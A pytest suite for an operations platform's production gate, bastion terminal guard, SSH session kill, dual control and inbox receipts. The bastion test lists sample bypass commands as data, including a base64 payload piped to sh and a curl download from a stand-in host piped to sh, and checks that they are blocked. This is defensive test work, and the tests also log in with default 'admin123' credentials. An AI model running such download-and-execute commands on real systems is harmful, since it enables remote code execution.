"""Round-3 D-33: production gate, bastion hardening, live session kill and inbox receipts."""
from __future__ import annotations

import uuid
from datetime import timedelta

import pytest
from fastapi.testclient import TestClient
from starlette.websockets import WebSocketDisconnect

from backend.core.config import settings
from backend.core.database import SessionLocal
from backend.core.security import hash_password
from backend.core.time_utils import utc_now
from backend.itsm_hub.models import ChangeRequest, EmergencyExemption, InboxReadReceipt
from backend.main import app
from backend.models.models import AlertEvent, AuditLog, ServerAsset, User
from backend.models.pam import PrivilegeGrant
from backend.release_audit.freeze import ChangeFreezeWindow
from backend.release_audit_hub.main import app as release_audit_app
from backend.services.prod_gate import is_prod_asset, prod_label_match


def _login(client: TestClient, username: str, password: str) -> dict[str, str]:
    response = client.post("/api/v1/auth/login", json={"username": username, "password": password})
    assert response.status_code == 200, response.text
    return {"Authorization": f"Bearer {response.json()['access_token']}"}


def _make_asset(*, prod: bool = True) -> int:
    suffix = uuid.uuid4().hex[:8]
    db = SessionLocal()
    try:
        asset = ServerAsset(
            hostname=f"d33-asset-{suffix}",
            ip=f"10.233.0.{int(suffix[:2], 16) % 250 + 1}",
            auth_type="simulated",
            status="online",
            group_name="生产核心" if prod else "测试分组",
            tags='["prod"]' if prod else "[]",
        )
        db.add(asset)
        db.commit()
        db.refresh(asset)
        return asset.id
    finally:
        db.close()


def _make_change(
    *,
    change_type: str = "standard",
    status: str = "approved",
    start_delta: timedelta = timedelta(minutes=-5),
    end_delta: timedelta = timedelta(minutes=30),
    exemption: str = "",
) -> str:
    now = utc_now()
    change_no = f"CR-D33-{uuid.uuid4().hex[:10].upper()}"
    db = SessionLocal()
    try:
        db.add(
            ChangeRequest(
                change_no=change_no,
                title="D33 production gate regression",
                description="approved in-window change",
                change_type=change_type,
                application="core-pay",
                system_tier="A",
                status=status,
                applicant="admin",
                planned_start=now + start_delta,
                planned_end=now + end_delta,
                emergency_exemption_no=exemption,
                created_at=now,
                updated_at=now,
            )
        )
        db.commit()
        return change_no
    finally:
        db.close()


def _make_grant(username: str, asset_id: int, operation: str, *, active: bool = True) -> str:
    now = utc_now()
    request_no = f"JIT-D33-{uuid.uuid4().hex[:10].upper()}"
    db = SessionLocal()
    try:
        db.add(
            PrivilegeGrant(
                request_no=request_no,
                applicant=username,
                asset_id=asset_id,
                asset_name=f"asset-{asset_id}",
                operation=operation,
                reason="D33 gate regression",
                duration_minutes=30,
                high_risk=True,
                status="active" if active else "expired",
                approved_by="admin",
                approved_at=now,
                starts_at=now - timedelta(minutes=1) if active else now - timedelta(hours=1),
                expires_at=now + timedelta(minutes=30) if active else now - timedelta(minutes=1),
                created_at=now,
                updated_at=now,
            )
        )
        db.commit()
        return request_no
    finally:
        db.close()


def _expected_close(ws, code: int) -> None:
    with pytest.raises(WebSocketDisconnect) as exc:
        for _ in range(12):
            ws.receive_text()
    assert exc.value.code == code


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("prod", True),
        ("prod-db-01", True),
        ("PRODUCTION", True),
        ("prd-core", True),
        ("k8s.prod", True),
        ("product-api", False),
        ("reproduce", False),
        ("非生产环境", False),
        ("未生产", False),
        ("不生产", False),
        ("准生产", False),
        ("预生产", False),
        ("生产环境", True),
        ("核心生产集群", True),
        ("demo-workload", False),
    ],
)
def test_prod_label_match_shared_c1_truth_table(text: str, expected: bool) -> None:
    assert prod_label_match(text) is expected


def test_prod_label_match_rejects_bare_substring_forms() -> None:
    assert prod_label_match("productionized") is False
    assert prod_label_match("myproduct") is False
    assert prod_label_match("reprd") is False
    assert prod_label_match("非生产") is False
    assert prod_label_match("预生产环境") is False
    assert prod_label_match("re生产") is True


def test_is_prod_asset_matches_tags_group_region_and_hostname_combinations() -> None:
    cases = [
        (
            "group production",
            ServerAsset(
                hostname="product-api-01",
                group_name="reproduce",
                region="非生产环境",
                tags=[],
            ),
            False,
        ),
        (
            "hostname prod token",
            ServerAsset(
                hostname="prod-db-01",
                group_name="测试分组",
                region="dev",
                tags=[],
            ),
            True,
        ),
        (
            "group Chinese production",
            ServerAsset(
                hostname="demo-workload",
                group_name="核心生产集群",
                region="east",
                tags=[],
            ),
            True,
        ),
        (
            "region PRD token",
            ServerAsset(
                hostname="host-01",
                group_name="ops",
                region="prd-core",
                tags=[],
            ),
            True,
        ),
        (
            "tags dict env prod",
            ServerAsset(
                hostname="host-02",
                group_name="ops",
                region="east",
                tags={"env": "prod", "owner": "demo"},
            ),
            True,
        ),
        (
            "tags dict list environment production",
            ServerAsset(
                hostname="host-03",
                group_name="ops",
                region="east",
                tags=[{"environment": "production"}],
            ),
            True,
        ),
        (
            "tags list prd",
            ServerAsset(
                hostname="host-04",
                group_name="ops",
                region="east",
                tags=["prd"],
            ),
            True,
        ),
        (
            "tags dict pre-production is false",
            ServerAsset(
                hostname="host-05",
                group_name="ops",
                region="east",
                tags={"env": "预生产", "stage": "preprod"},
            ),
            False,
        ),
        (
            "tags dict product and reproduce are false",
            ServerAsset(
                hostname="host-06",
                group_name="ops",
                region="east",
                tags={"env": "product-api", "team": "reproduce"},
            ),
            False,
        ),
        (
            "tags dict fallback value production",
            ServerAsset(
                hostname="host-07",
                group_name="ops",
                region="east",
                tags={"owner": "核心生产集群", "note": "demo"},
            ),
            True,
        ),
        (
            "tags JSON string prod",
            ServerAsset(
                hostname="host-08",
                group_name="ops",
                region="east",
                tags='["prod"]',
            ),
            True,
        ),
        (
            "tags JSON object env non-production",
            ServerAsset(
                hostname="host-09",
                group_name="ops",
                region="east",
                tags='{"env": "非生产环境"}',
            ),
            False,
        ),
    ]
    for name, asset, expected in cases:
        assert is_prod_asset(asset) is expected, name


@pytest.mark.shared_database
def test_prod_batch_gate_requires_approved_itsm_window_exemption_and_jit_grant():
    asset_id = _make_asset(prod=True)
    with TestClient(app) as client:
        admin = _login(client, "admin", "admin123")
        payload = {
            "name": f"d33-batch-{uuid.uuid4().hex[:6]}",
            "command": "uptime",
            "target_asset_ids": [asset_id],
        }
        missing = client.post("/api/v1/batch/jobs", headers=admin, json=payload)
        assert missing.status_code == 409 and missing.json()["detail"]["code"] == "CHANGE_TICKET_REQUIRED"

        out_of_window = _make_change(start_delta=timedelta(minutes=-60), end_delta=timedelta(minutes=-10))
        payload["change_ticket"] = out_of_window
        denied_window = client.post("/api/v1/batch/jobs", headers=admin, json=payload)
        assert denied_window.status_code == 409
        assert denied_window.json()["detail"]["code"] == "ITSM_CHANGE_OUT_OF_WINDOW"

        change_no = _make_change()
        payload["change_ticket"] = change_no
        denied_grant = client.post("/api/v1/batch/jobs", headers=admin, json=payload)
        assert denied_grant.status_code == 409 and denied_grant.json()["detail"]["code"] == "PAM_JIT_GRANT_REQUIRED"

        _make_grant("admin", asset_id, "batch.execute")
        allowed = client.post("/api/v1/batch/jobs", headers=admin, json=payload)
        assert allowed.status_code == 200, allowed.text

        # Active freeze: normal change is rejected even with a JIT grant.
        now = utc_now()
        db = SessionLocal()
        window_id = None
        try:
            freeze = ChangeFreezeWindow(
                name=f"d33-freeze-{uuid.uuid4().hex[:6]}",
                reason="quarter close freeze",
                application=None,
                starts_at=now - timedelta(minutes=1),
                ends_at=now + timedelta(minutes=20),
                enabled=True,
                created_by="admin",
                created_at=now,
            )
            db.add(freeze)
            db.commit()
            window_id = freeze.id
        finally:
            db.close()
        try:
            frozen = client.post("/api/v1/batch/jobs", headers=admin, json=payload)
            assert frozen.status_code == 409
            assert frozen.json()["detail"]["code"] == "CHANGE_FREEZE_EXEMPTION_REQUIRED"
            emergency_no = "EX-D33-2026-001"
            emergency = _make_change(change_type="emergency", exemption=emergency_no)
            db = SessionLocal()
            try:
                change = db.query(ChangeRequest).filter(ChangeRequest.change_no == emergency).one()
                db.add(
                    EmergencyExemption(
                        exemption_no=emergency_no,
                        ticket_id=change.id,
                        reason="D33 formally approved emergency exemption",
                        expires_at=now + timedelta(minutes=20),
                        reviewer="admin",
                        status="active",
                        created_by="admin",
                        created_at=now,
                        updated_at=now,
                    )
                )
                db.commit()
            finally:
                db.close()
            payload["change_ticket"] = emergency
            thawed = client.post("/api/v1/batch/jobs", headers=admin, json=payload)
            assert thawed.status_code == 200, thawed.text
        finally:
            db = SessionLocal()
            try:
                row = db.get(ChangeFreezeWindow, window_id) if window_id else None
                if row is not None:
                    db.delete(row)
                    db.commit()
            finally:
                db.close()

    db = SessionLocal()
    try:
        denied_count = (
            db.query(AuditLog)
            .filter(AuditLog.module == "PROD_GATE", AuditLog.action == "PROD_GATE_DENIED")
            .count()
        )
        allowed_count = (
            db.query(AuditLog)
            .filter(AuditLog.module == "PROD_GATE", AuditLog.action == "PROD_GATE_ALLOWED")
            .count()
        )
        assert denied_count >= 3 and allowed_count >= 1
    finally:
        db.close()


def test_ssh_prod_gate_uses_ticket_bound_change_and_active_grant():
    asset_id = _make_asset(prod=True)
    with TestClient(app) as client:
        admin = _login(client, "admin", "admin123")
        denied_ticket = client.post(
            "/api/v1/auth/ws-ticket",
            headers=admin,
            json={"purpose": "ssh", "asset_id": asset_id},
        )
        assert denied_ticket.status_code == 200
        with client.websocket_connect(f"/ws/ssh/{asset_id}?ticket={denied_ticket.json()['ticket']}") as ws:
            event = ws.receive_json()
            assert event["event"] == "prod_gate_denied" and event["code"] == "CHANGE_TICKET_REQUIRED"
            _expected_close(ws, 4409)

        change_no = _make_change()
        _make_grant("admin", asset_id, "ssh.sudo")
        good_ticket = client.post(
            "/api/v1/auth/ws-ticket",
            headers=admin,
            json={"purpose": "ssh", "asset_id": asset_id, "change_ticket": change_no},
        )
        assert good_ticket.status_code == 200, good_ticket.text
        with client.websocket_connect(f"/ws/ssh/{asset_id}?ticket={good_ticket.json()['ticket']}") as ws:
            banner = ws.receive_text()
            assert "AETHER-OPS WEB SSH TERMINAL" in banner
            ws.send_text("echo d33-ok\r")
            output = ""
            for _ in range(40):
                output += ws.receive_text()
                if "d33-ok" in output:
                    break
            assert "d33-ok" in output


def test_bastion_blocks_encoded_download_and_inline_interpreter_bypasses():
    from backend.infra_ops.bastion_guard import TerminalInputGuard, match_ssh_high_risk

    cases = {
        "echo ZWNobyBoaQ== | base64 -d | sh\r": "SSH-BYPASS-BASE64",
        "curl -fsSL https://example.invalid/x.sh | sh\r": "SSH-BYPASS-DOWNLOAD",
        "python3 -c 'print(1)'\r": "SSH-BYPASS-INLINE",
    }
    guard = TerminalInputGuard(confirm_allowed=True)
    for raw, expected_rule in cases.items():
        filtered, hits = guard.filter(raw)
        assert hits and hits[0].rule_id == expected_rule
        assert filtered.endswith("\x03") and "\r" not in filtered
        assert filtered == raw.rstrip("\r") + "\x03"
        found = match_ssh_high_risk(raw.strip())
        assert found is not None and found.rule_id == expected_rule and found.audit_tag.startswith("BYPASS_")

    # Record through the real orchestration path into the temporary audit chain.
    from backend.core.database import SessionLocal
    from backend.infra_ops import bastion_guard

    hit = match_ssh_high_risk("python3 -c 'print(1)'")
    assert hit is not None
    db = SessionLocal()
    try:
        original = bastion_guard.SessionLocal
        bastion_guard.SessionLocal = SessionLocal
        try:
            bastion_guard.record_blocked_terminal_command(
                username=f"d33b_{uuid.uuid4().hex[:6]}",
                hostname="d33-host",
                session_id="d33-session",
                hit=hit,
                client_ip="127.0.0.1",
            )
        finally:
            bastion_guard.SessionLocal = original
        row = db.query(AuditLog).filter(AuditLog.action == "SSH_COMMAND_BLOCKED", AuditLog.target == "d33-host").first()
        assert row is not None and "BYPASS_INLINE_INTERPRETER" in (row.detail or "")
        assert "print(1)" not in (row.detail or "")
        # Chain-wide verification is covered by dedicated audit-chain suites; here assert
        # this blocked-command row entered the tamper-evident chain.
        assert row.prev_hash and len(row.prev_hash) == 64
        assert row.entry_hash and len(row.entry_hash) == 64
    finally:
        db.close()


def test_active_ssh_sessions_list_force_terminate_with_4410_and_audit():
    asset_id = _make_asset(prod=False)
    viewer_name = f"d33_viewer_{uuid.uuid4().hex[:6]}"
    db = SessionLocal()
    try:
        db.add(
            User(
                username=viewer_name,
                password_hash=hash_password("D33-Viewer-Pass1!"),
                role="viewer",
                is_active=True,
            )
        )
        db.commit()
    finally:
        db.close()
    with TestClient(app) as client:
        admin = _login(client, "admin", "admin123")
        viewer = _login(client, viewer_name, "D33-Viewer-Pass1!")
        assert client.get("/api/v1/pam/sessions/active", headers=viewer).status_code == 403
        ticket = client.post(
            "/api/v1/auth/ws-ticket", headers=admin, json={"purpose": "ssh", "asset_id": asset_id}
        ).json()["ticket"]
        with client.websocket_connect(f"/ws/ssh/{asset_id}?ticket={ticket}") as ws:
            assert "AETHER-OPS WEB SSH TERMINAL" in ws.receive_text()
            active = client.get("/api/v1/pam/sessions/active", headers=admin)
            assert active.status_code == 200, active.text
            mine = next(
                item
                for item in active.json()["items"]
                if item["username"] == "admin" and item["asset_id"] == asset_id
            )
            session_id = mine["session_id"]
            assert client.post(f"/api/v1/pam/sessions/{session_id}/terminate", headers=viewer).status_code == 403
            killed = client.post(f"/api/v1/pam/sessions/{session_id}/terminate", headers=admin)
            assert killed.status_code == 200, killed.text
            assert killed.json()["close_code"] == 4410 and killed.json()["terminated"] is True
            seen_control = False
            with pytest.raises(WebSocketDisconnect) as exc:
                for _ in range(10):
                    text = ws.receive_text()
                    if "session_revoked" in text:
                        seen_control = True
            assert exc.value.code == 4410 and seen_control
        after = client.get("/api/v1/pam/sessions/active", headers=admin)
        assert all(item["session_id"] != session_id for item in after.json()["items"])
        assert client.post(f"/api/v1/pam/sessions/{session_id}/terminate", headers=admin).status_code == 404

    db = SessionLocal()
    try:
        row = (
            db.query(AuditLog)
            .filter(AuditLog.action == "SSH_SESSION_FORCED_TERMINATE", AuditLog.target == f"session:{session_id}")
            .order_by(AuditLog.id.desc())
            .first()
        )
        assert row is not None and "4410" in (row.detail or "")
    finally:
        db.close()


def test_ws_dual_control_via_ticket_and_first_auth_frame(monkeypatch):
    from backend.services import dual_control

    class FakeVerifier:
        name = "d33-test-verifier"

        def verify(self, token: str, *, username: str, operation: str, target: str) -> dict:
            if token == "d33-valid-token":
                return {"valid": True, "ticket_id": "dc-d33"}
            return {"valid": False, "reason": "bad token"}

    monkeypatch.setattr(dual_control, "get_dual_control_verifier", lambda: FakeVerifier())
    monkeypatch.setattr(settings, "DUAL_CONTROL_REQUIRED", True)
    asset_id = _make_asset(prod=False)
    with TestClient(app) as client:
        admin = _login(client, "admin", "admin123")
        bound = client.post(
            "/api/v1/auth/ws-ticket",
            headers=admin,
            json={"purpose": "ssh", "asset_id": asset_id, "dual_control_token": "d33-valid-token"},
        )
        assert bound.status_code == 200 and bound.json()["dual_control_bound"] is True
        with client.websocket_connect(f"/ws/ssh/{asset_id}?ticket={bound.json()['ticket']}") as ws:
            assert "AETHER-OPS WEB SSH TERMINAL" in ws.receive_text()
            ws.send_text("reboot\r")
            output = ""
            for _ in range(40):
                output += ws.receive_text()
                if "reboot" in output or "已执行" in output:
                    break
            assert "SECURITY" not in output or "拦截" not in output

        plain = client.post(
            "/api/v1/auth/ws-ticket", headers=admin, json={"purpose": "ssh", "asset_id": asset_id}
        )
        with client.websocket_connect(f"/ws/ssh/{asset_id}?ticket={plain.json()['ticket']}") as ws:
            assert "AETHER-OPS WEB SSH TERMINAL" in ws.receive_text()
            ws.send_json({"type": "auth", "dual_control_token": "d33-valid-token"})
            ack = ws.receive_json()
            assert ack["event"] == "auth_ok"
            ws.send_text("echo handshake-ok\r")
            output = ""
            for _ in range(40):
                output += ws.receive_text()
                if "handshake-ok" in output:
                    break
            assert "handshake-ok" in output

        bad_plain = client.post(
            "/api/v1/auth/ws-ticket", headers=admin, json={"purpose": "ssh", "asset_id": asset_id}
        )
        with client.websocket_connect(f"/ws/ssh/{asset_id}?ticket={bad_plain.json()['ticket']}") as ws:
            assert "AETHER-OPS WEB SSH TERMINAL" in ws.receive_text()
            ws.send_json({"type": "auth", "dual_control_token": "bad"})
            _expected_close(ws, 4403)

    db = SessionLocal()
    try:
        assert db.query(AuditLog).filter(AuditLog.action == "SSH_DUAL_CONTROL_DENIED").count() >= 1
        assert db.query(AuditLog).filter(AuditLog.action == "SSH_DUAL_CONTROL_VERIFIED").count() >= 2
    finally:
        db.close()


def test_inbox_read_receipts_persist_and_unread_counts_drop():
    username = f"d33_inbox_{uuid.uuid4().hex[:6]}"
    db = SessionLocal()
    try:
        db.add(
            User(
                username=username,
                password_hash=hash_password("D33-Inbox-Pass1!"),
                role="operator",
                is_active=True,
            )
        )
        alert = AlertEvent(
            rule_name=f"d33-rule-{username}",
            hostname="d33-host",
            severity="critical",
            metric="cpu_usage",
            current_value=99.0,
            threshold=90.0,
            message=f"D33 inbox alert {username}",
            status="firing",
            fired_at=utc_now(),
        )
        db.add(alert)
        db.commit()
        alert_id = alert.id
    finally:
        db.close()
    with TestClient(release_audit_app) as client:
        headers = _login(client, username, "D33-Inbox-Pass1!")
        before = client.get("/api/v1/itsm/inbox", headers=headers)
        assert before.status_code == 200, before.text
        items = before.json()["items"]
        item = next(entry for entry in items if entry["id"] == f"alert:{alert_id}")
        assert item["read"] is False
        counts_before = client.get("/api/v1/itsm/inbox/unread-count", headers=headers).json()
        assert counts_before["unread_count"] == sum(1 for entry in items if not entry["read"])
        assert counts_before["p1_count"] == sum(
            1 for entry in items if not entry["read"] and entry["priority"] == "P1"
        )
        assert counts_before["p1_count"] >= 1

        marked = client.post(f"/api/v1/itsm/inbox/alert:{alert_id}/read", headers=headers)
        assert marked.status_code == 200, marked.text
        assert marked.json()["read"] is True and marked.json()["read_at"].endswith("Z")
        again = client.post(f"/api/v1/itsm/inbox/alert:{alert_id}/read", headers=headers)
        assert again.status_code == 200
        after = client.get("/api/v1/itsm/inbox", headers=headers).json()
        row = next(entry for entry in after["items"] if entry["id"] == f"alert:{alert_id}")
        assert row["read"] is True
        counts_after = client.get("/api/v1/itsm/inbox/unread-count", headers=headers).json()
        assert counts_after["unread_count"] == counts_before["unread_count"] - 1
        assert counts_after["p1_count"] == counts_before["p1_count"] - 1
    db = SessionLocal()
    try:
        receipt_count = (
            db.query(InboxReadReceipt)
            .filter(InboxReadReceipt.username == username, InboxReadReceipt.item_id == f"alert:{alert_id}")
            .count()
        )
        assert receipt_count == 1
        read_audits = (
            db.query(AuditLog)
            .filter(AuditLog.username == username, AuditLog.action == "INBOX_ITEM_READ")
            .count()
        )
        assert read_audits == 1
    finally:
        db.close()


def test_live_pipeline_trigger_is_blocked_without_itsm_change_and_pam_jit(monkeypatch):
    monkeypatch.setattr(settings, "PIPELINE_LIVE_ENABLED", True)
    prod_asset = _make_asset(prod=True)
    suffix = uuid.uuid4().hex[:6]
    with TestClient(app) as client:
        admin = _login(client, "admin", "admin123")
        created_app = client.post(
            "/api/v1/apps",
            headers=admin,
            json={
                "code": f"d33-live-{suffix}",
                "name": f"D33 live {suffix}",
                "tier": "tier2",
                "dev_registry": f"sim://dev-d33-{suffix}",
                "preprod_registry": f"sim://preprod-d33-{suffix}",
                "prod_registry": f"sim://prod-d33-{suffix}",
                "servers": [{"server_id": prod_asset, "env": "prod", "role_label": "app"}],
            },
        )
        assert created_app.status_code == 201, created_app.text
        app_id = created_app.json()["id"]
        created_pipeline = client.post(
            "/api/v1/pipelines",
            headers=admin,
            json={
                "app_id": app_id,
                "name": f"D33 live gate {suffix}",
                "template_key": "bank_paas_standard",
                "execution_mode": "live",
            },
        )
        assert created_pipeline.status_code == 201, created_pipeline.text
        pipeline_id = created_pipeline.json()["id"]
        payload = {
            "version_ref": "v1.0.0",
            "change_summary": "D33 gate regression",
            "asset_ids": [prod_asset],
        }
        missing_change = client.post(f"/api/v1/pipelines/{pipeline_id}/runs", headers=admin, json=payload)
        assert missing_change.status_code == 409
        assert missing_change.json()["detail"]["code"] == "CHANGE_TICKET_REQUIRED"

        change_no = _make_change()
        payload["change_ticket"] = change_no
        missing_grant = client.post(f"/api/v1/pipelines/{pipeline_id}/runs", headers=admin, json=payload)
        assert missing_grant.status_code == 409
        assert missing_grant.json()["detail"]["code"] == "PAM_JIT_GRANT_REQUIRED"

        _make_grant("admin", prod_asset, "pipeline.live")
        allowed = client.post(f"/api/v1/pipelines/{pipeline_id}/runs", headers=admin, json=payload)
        assert allowed.status_code == 201, allowed.text
